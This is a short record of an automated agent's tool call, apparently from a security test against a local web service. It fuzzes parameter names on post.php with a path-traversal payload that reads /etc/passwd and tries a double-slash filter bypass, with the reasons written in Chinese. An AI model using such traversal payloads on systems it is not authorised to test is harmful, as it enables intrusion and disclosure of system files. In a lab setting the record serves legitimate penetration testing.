# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"param_name_fuzz","params":{"fuzztag":true,"keyword":"root:x:","max-body-size":200,"max-requests":20,"packet":"GET /post.php?{{params(p)}}=../../../../etc/passwd HTTP/1.1\r\nHost: 127.0.0.1:32987\r\nConnection: close\r\n\r\n","timeout":20,"variables":{"p":["file","page","post","name","p","path","include","doc","article","view","f","template","url","src","lang","id"]}},"reason":"枚举 post.php 其他可能参与 include 的参数名","tool_name":"do_http_request"},{"identifier":"double_slash_post","params":{"max-body-size":200,"packet":"GET /post.php?id=//ScriptKiddie.php HTTP/1.1\r\nHost: 127.0.0.1:32987\r\nConnection: close\r\n\r\n","timeout":15},"reason":"验证多斜杠归一化与过滤仅针对 ..","tool_name":"do_http_request"}],"identifier":"fuzz_param_and_slash"}
```

